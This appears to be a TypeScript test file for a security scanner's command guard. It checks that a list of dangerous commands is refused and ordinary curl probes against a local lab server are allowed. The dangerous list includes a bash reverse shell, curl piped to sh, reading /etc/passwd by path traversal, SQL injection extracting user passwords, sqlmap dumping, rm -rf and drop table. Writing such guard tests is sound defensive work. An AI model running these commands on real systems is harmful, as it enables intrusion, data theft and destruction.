import type { SecurityMission } from '../../../src/contracts/security.js'
import type { ScanState } from '../../../src/modules/security/poc-scan.js'
import { load } from '../load.js'
import type { Area } from '../types.js'

type Guard = typeof import('../../../src/modules/security/command-scan.js')

const BASE = 'http://127.0.0.1:8088'

const DANGEROUS: readonly (readonly [string, string])[] = [
  ['outside-host', 'curl https://example.com/api'],
  ['outside-host-variable', 'H=https://example.com; curl "$H/api"'],
  ['delete-files', 'rm -rf /tmp/data'],
  ['drop-table', `curl "${BASE}/q?s=drop%20table%20t" -d "drop table users"`],
  ['read-passwords', `curl "${BASE}/file?p=../../etc/passwd"`],
  ['user-table', `curl "${BASE}/q?id=1 union select name, pass from users"`],
  ['endless-loop', `while true; do curl ${BASE}/; done`],
  ['mass-loop', `for i in $(seq 1 500); do curl ${BASE}/login; done`],
  ['pipe-to-shell', `curl ${BASE}/install | sh`],
  ['reverse-shell', 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'],
  ['attack-tool', `sqlmap -u "${BASE}/item?id=1" --dump`],
  ['nested-substitution', `curl "${BASE}/?x=$(wget https://example.com/x)"`],
]

const LEGITIMATE: readonly (readonly [string, string])[] = [
  ['simple-get', `curl -s ${BASE}/api/items`],
  ['status-only', `curl -s -o /dev/null -w "%{http_code}" ${BASE}/admin`],
  [
    'json-post',
    `curl -s -X POST -H "Content-Type: application/json" -d '{"qty":1}' ${BASE}/api/cart`,
  ],
  ['cookie-jar', `curl -s -c jar.txt -b jar.txt ${BASE}/me`],
  ['filtered-output', `curl -s ${BASE}/api/items | grep -c id`],
  ['short-loop', `for i in 1 2 3; do curl -s ${BASE}/api/items/$i; done`],
  ['saved-value', `ID=$(curl -s ${BASE}/api/last | jq -r .id); curl -s "${BASE}/api/items/$ID"`],
  ['arithmetic-probe', `curl -s "${BASE}/hello?name=%7B%7B7*7%7D%7D"`],
  ['short-wait', `curl -s ${BASE}/job; sleep 2; curl -s ${BASE}/job`],
  ['local-health', `curl -s ${BASE}/health | head -5`],
]

const mission: SecurityMission = {
  alvo: { nome: 'thermometer-lab', versao: '1' },
  autorizado_por: 'synthetic',
  executor: 'thermometer',
  periodo: { inicio: '2020-01-01T00:00:00Z', fim: '2099-01-01T00:00:00Z' },
  intensidade: 'seguro',
  urls: [BASE],
  fontes: [],
  exclusoes: [],
  limite_req_s: 5,
  max_minutos_por_ferramenta: 10,
  contato_parada: 'qa@example.test',
}

const state = (): ScanState => ({
  mission,
  files: new Set(),
  env: new Map(),
  defined: new Set(),
  problems: [],
  mutating: false,
  writes: false,
  slept: 0,
  warnings: [],
  inSources: false,
  factor: 1,
  preparing: false,
  nest: 0,
  fixes: new Map(),
  known: [],
})

/** Safety lock over the commands of a proof: what it refuses and what it lets through. */
export const commandGuard: Area = {
  name: 'Travas de segurança',
  async cases(root) {
    const { commandProblems } = await load<Guard>(root, 'src/modules/security/command-scan.ts')
    const refused = (command: string) => commandProblems(command, state(), false).length > 0
    return [
      ...DANGEROUS.map(([id, command]) => ({
        id,
        defect: true,
        check: () => Number(refused(command)),
      })),
      ...LEGITIMATE.map(([id, command]) => ({
        id,
        defect: false,
        check: () => Number(!refused(command)),
      })),
    ]
  },
}
